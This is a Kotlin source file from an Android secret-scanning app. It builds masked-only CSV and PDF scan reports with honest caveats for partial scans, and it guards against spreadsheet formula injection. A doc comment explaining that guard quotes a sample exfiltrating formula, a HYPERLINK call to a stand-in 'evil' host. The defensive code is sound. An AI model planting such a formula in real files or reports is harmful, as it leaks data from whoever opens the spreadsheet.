// Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
// SPDX-License-Identifier: Apache-2.0

package com.awslabs.ferretscan

/**
 * Pure, testable report formatting — the Android counterpart to iOS
 * `ReportGenerator`. It turns a scan's flattened findings + summary into a CSV
 * string and a structured PDF model; the Android-specific rendering (PdfDocument)
 * and the SAF write live in [ReportExporter], which has no formatting logic of its
 * own. Splitting it this way keeps the field selection and the exact column/line
 * shapes unit-testable without an Android runtime.
 *
 * MASKED-ONLY INVARIANT (SPEC §7): every value that reaches a report comes from
 * [Finding.masked] / friendly titles / band labels / line numbers — NEVER from
 * [Finding.matchText], [Finding.contextBefore], or [Finding.contextAfter] (the raw
 * secret + surrounding text). This holds regardless of on-screen reveal state,
 * mirroring iOS, which likewise reads only `masked`. The exporter must therefore
 * never be handed raw values; the pure functions here simply never read those
 * fields, so even a findings list that happens to carry revealed raw text exports
 * only masks.
 */
object ReportBuilder {

    /** Aggregate counts for the report header, mirroring the Dashboard summary. */
    data class Summary(
        val folderName: String,
        val filesScanned: Int,
        val totalFindings: Int,
        val filesWithFindings: Int,
        val highRisk: Int,
        /**
         * Files the engine could not fully read. Carried on the summary rather than
         * passed alongside the findings because a file with zero findings has no
         * [FlatFinding] to ride on — which is exactly how it used to vanish from the
         * report entirely. Defaulted so existing callers and tests still compile.
         */
        val incompleteFiles: List<IncompleteFile> = emptyList(),
        /**
         * True when the user stopped the scan before it finished. A different fact from
         * [incompleteFiles] — those are files the engine opened but could not fully
         * read, whereas a stopped scan's remaining files were never opened at all, so
         * they cannot appear in any list here. Both invalidate a clean claim.
         * Defaulted so existing callers and tests still compile.
         */
        val stoppedEarly: Boolean = false,
        /**
         * How much the scan reported. **Deliberately has no default**, unlike the two
         * fields above: a report is the surface that outlives the screen, so the compiler
         * naming every construction site is worth more here than source compatibility.
         * iOS makes it a required parameter for the same reason.
         */
        val sensitivity: FindingSensitivity,
        /**
         * The full scope disclosure — disabled detectors AND withheld bands, already
         * joined (`CoverageInfo.caveat`). Null when the scan was full. Passed in rather
         * than derived here because the detector counts live in the UI layer; [sensitivity]
         * alone could only ever tell half of it, which is the understatement this exists
         * to avoid.
         */
        val coverageCaveat: String? = null,
    )

    /**
     * A file that was scanned but not fully read, and the engine's reason. Present in
     * a report so a file that could not be examined is visible as a caveat instead of
     * being silently absent.
     */
    data class IncompleteFile(val name: String, val reason: String)

    /** One finding's report-safe projection — masked fields only. */
    data class Row(
        val fileName: String,
        val typeTitle: String,
        val confidenceLabel: String,
        val confidenceScore: Int,
        val line: Int,
        val masked: String,
        val validator: String,
        val assessment: String,
    )

    /** A file heading plus its findings, for the PDF's "Findings by File" section. */
    data class FileGroup(val fileName: String, val findings: List<Row>)

    /** Structured PDF content; [ReportExporter] lays this out onto pages. */
    data class PdfModel(
        val title: String,
        val folderName: String,
        val dateLine: String,
        val summaryLine: String,
        val groups: List<FileGroup>,
        // Shown in place of the file sections when nothing was found — a security
        // app must state a clean result explicitly rather than render a blank page.
        // NULL whenever any file was incomplete: an unqualified clean claim over a
        // partial scan is the same false-clean defect this report used to print.
        val emptyMessage: String?,
        // Beneath [emptyMessage], naming the confidence bands the scan did not report, so
        // a clean PDF from a narrowed scan cannot be read as a clean bill of health.
        val emptyCaveat: String? = null,
        // The partial-scan caveat and one line per unread file. A PDF gets forwarded
        // as evidence long after the screen is gone, so the qualification has to
        // travel with it.
        val incompleteNote: String? = null,
        val incompleteLines: List<String> = emptyList(),
    )

    const val TITLE = "Ferret Scan Report"

    /** The report-safe projection of a flattened finding. Reads NO raw fields. */
    private fun row(f: FlatFinding): Row {
        val assessment = f.finding.verdictLabel.ifEmpty { "Uncertain" }
        return Row(
            fileName = f.fileName,
            typeTitle = f.finding.typeTitle,
            confidenceLabel = f.finding.confidence.label,
            confidenceScore = f.finding.confidenceScore,
            line = f.finding.line,
            masked = f.finding.masked,
            validator = f.finding.validator,
            assessment = assessment,
        )
    }

    /**
     * The CSV body. Columns match iOS exactly:
     * `File,Finding Type,Confidence,Score,Line,Masked Value,Detector,Assessment`.
     * Files are ordered by name (case-insensitive); findings keep their in-file
     * order. Every text cell is quoted and internal quotes are doubled, per RFC 4180.
     */
    fun csv(
        findings: List<FlatFinding>,
        incompleteFiles: List<IncompleteFile> = emptyList(),
        // Null means "everything was reported" — no caveat row. A CSV gets filtered,
        // pivoted and re-shared, so the scope has to be IN the data, not in a covering note.
        coverageCaveat: String? = null,
    ): String {
        val sb = StringBuilder()
        sb.append("File,Finding Type,Confidence,Score,Line,Masked Value,Detector,Assessment\n")
        findings
            .sortedWith(compareBy(String.CASE_INSENSITIVE_ORDER) { it.fileName })
            .forEach { f ->
                val r = row(f)
                sb.append(q(r.fileName)).append(',')
                    .append(q(r.typeTitle)).append(',')
                    .append(q(r.confidenceLabel)).append(',')
                    .append(r.confidenceScore).append(',')
                    .append(r.line).append(',')
                    .append(q(r.masked)).append(',')
                    .append(q(r.validator)).append(',')
                    .append(q(r.assessment)).append('\n')
            }
        // A row per file the engine could not fully read. Without these, a file with
        // zero findings produces NO row — so an unreadable file disappeared from the
        // export rather than carrying a caveat, which reads as "nothing found in it".
        // The type column says so explicitly, so a spreadsheet filter surfaces them.
        incompleteFiles
            .sortedWith(compareBy(String.CASE_INSENSITIVE_ORDER) { it.name })
            .forEach { f ->
                sb.append(q(f.name)).append(',')
                    .append(q("(not fully scanned)")).append(',')
                    .append(",,,,")     // confidence, score, line, masked: none apply
                    .append(',')
                    .append(q(f.reason.ifBlank { "Scan did not fully complete" }))
                    .append('\n')
            }
        // One trailing caveat row when the scan was narrowed, in the same shape as the
        // incomplete rows above so a spreadsheet filter on the type column surfaces both.
        if (coverageCaveat != null) {
            sb.append(q("(whole scan)")).append(',')
                .append(q("(scan narrowed)")).append(',')
                .append(",,,,")     // confidence, score, line, masked: none apply
                .append(',')
                .append(q(coverageCaveat))
                .append('\n')
        }
        return sb.toString()
    }

    /**
     * The structured PDF content. Groups findings by file (files with ≥1 finding
     * only), files ordered by name (case-insensitive, natural-ish), findings in
     * file order. When no file has findings, [PdfModel.emptyMessage] is set and
     * [PdfModel.groups] is empty.
     */
    fun pdf(summary: Summary, findings: List<FlatFinding>, dateLine: String): PdfModel {
        val groups = findings
            .groupBy { it.filePath }
            .map { (_, vals) -> FileGroup(vals.first().fileName, vals.map(::row)) }
            .sortedWith(compareBy(String.CASE_INSENSITIVE_ORDER) { it.fileName })

        val incomplete = summary.incompleteFiles
            .sortedWith(compareBy(String.CASE_INSENSITIVE_ORDER) { it.name })

        // "N files scanned" counted files that were never read, which overstates the
        // scan's coverage. Say how many were not fully read, right next to the count.
        val summaryLine = buildString {
            append("${summary.filesScanned} files scanned")
            // The level belongs on a report WITH findings too: "12 findings" over a
            // high-risk-only scan is a different statement than 12 out of everything.
            summary.coverageCaveat?.let { append(" ($it)") }
            // "N files scanned" is the count the scan REACHED. Say that it stopped right
            // where the count is read, or the number implies it was the whole folder.
            if (summary.stoppedEarly) append(" (scan stopped early)")
            if (incomplete.isNotEmpty()) append(" (${incomplete.size} not fully read)")
            append(" · ${summary.totalFindings} findings in ${summary.filesWithFindings} files")
            append(" · ${summary.highRisk} high-risk")
        }

        return PdfModel(
            title = TITLE,
            folderName = summary.folderName,
            dateLine = "Date: $dateLine",
            summaryLine = summaryLine,
            groups = groups,
            // Only claim a clean result when the whole scan actually completed. With
            // any file unread — or with the scan stopped before it got to them — this
            // stays null and the caveat below speaks instead: "No sensitive data found."
            // over a partial scan is a false negative wearing a reassuring label, and a
            // PDF outlives the screen that showed it.
            emptyMessage = if (groups.isEmpty() && incomplete.isEmpty() && !summary.stoppedEarly) {
                // Level-aware: only EVERYTHING may print "No sensitive data found." The
                // incomplete/stopped gates stay — they are the COVERAGE half, and Android
                // added them; the level is the DEPTH half, and a report needs both.
                "${summary.sensitivity.cleanHeadline}."
            } else {
                null
            },
            // Names the bands the clean claim above did not look at. Null at EVERYTHING,
            // and null whenever emptyMessage is null (there is no claim to qualify).
            emptyCaveat = summary.sensitivity.cleanCaveat,
            incompleteNote = when {
                // A stopped scan's unreached files cannot be listed (they were never
                // opened), so the note has to carry the caveat on its own.
                summary.stoppedEarly && incomplete.isEmpty() ->
                    "This scan was stopped before it finished. Files it did not reach " +
                        "were never examined and may contain undetected sensitive data."
                summary.stoppedEarly ->
                    "This scan was stopped before it finished, and ${incomplete.size} " +
                        "file(s) it did reach could not be fully read. Anything not " +
                        "examined may contain undetected sensitive data:"
                incomplete.isEmpty() -> null
                else ->
                    "${incomplete.size} file(s) could not be fully read and may contain " +
                        "undetected sensitive data:"
            },
            incompleteLines = incomplete.map { f ->
                val why = f.reason.ifBlank { "scan did not fully complete" }
                "${f.name} — $why"
            },
        )
    }

    /**
     * A single findings line as shown under a file heading in the PDF, mirroring
     * iOS: `type · confidence · Line N · masked`.
     */
    fun pdfFindingLine(r: Row): String =
        "${r.typeTitle}  ·  ${r.confidenceLabel}  ·  Line ${r.line}  ·  ${r.masked}"

    /**
     * A filename-safe stem for the exported files, e.g. `FerretScan-Report-<folder>`.
     * Mirrors iOS `sanitize`: `/` and spaces → `-`, then capped at 30 chars; also
     * strips other filesystem-hostile characters so a folder name can't inject path
     * separators or control chars into the suggested filename.
     */
    fun fileStem(folderName: String): String {
        val cleaned = folderName
            .map { c -> if (c == '/' || c == '\\' || c.isWhitespace() || c.isISOControl()) '-' else c }
            .joinToString("")
            .take(30)
        // Fall back to a stable stem when nothing meaningful survives sanitization —
        // e.g. an all-whitespace name collapses to only separators ("---").
        val stem = if (cleaned.all { it == '-' }) "scan" else cleaned
        return "FerretScan-Report-$stem"
    }

    /**
     * Quote a CSV cell (RFC 4180: wrap in quotes, double embedded quotes) AND
     * neutralize spreadsheet formula injection (CWE-1236). A cell that begins with
     * a formula trigger (`= + - @`, tab, or CR) is evaluated as a formula by
     * Excel/Sheets/LibreOffice even when quoted, so a scanned file literally named
     * e.g. `=HYPERLINK("http://evil"&A2)` would run/exfiltrate when the analyst
     * opens the report. We prefix such a cell with a single quote so the spreadsheet
     * treats it as literal text. The [fileName] column is the strongest vector (the
     * original filename reaches the cell verbatim), but every text cell goes through
     * here so all columns are covered.
     */
    private fun q(value: String): String {
        // displaySafe FIRST, and it is not redundant with the decode boundary: this is
        // a separate sink. A spreadsheet honours bidi overrides in a cell exactly as
        // Compose does, so a name that was neutralized for the screen must also be
        // neutralized on the way into the file — and `q` is reached by report rows
        // built from more than the decoded model. It also collapses any CR/LF to a
        // space, which stops a value forging an extra CSV row; quoting alone does not
        // prevent that for every consumer.
        val safe = value.displaySafe
        // The formula-injection guard runs on the neutralized text, so a leading
        // `=` that was hidden behind a zero-width character is still caught.
        val guarded =
            if (safe.isNotEmpty() && safe.first() in charArrayOf('=', '+', '-', '@', '\t', '\r'))
                "'$safe"
            else safe
        return "\"" + guarded.replace("\"", "\"\"") + "\""
    }
}
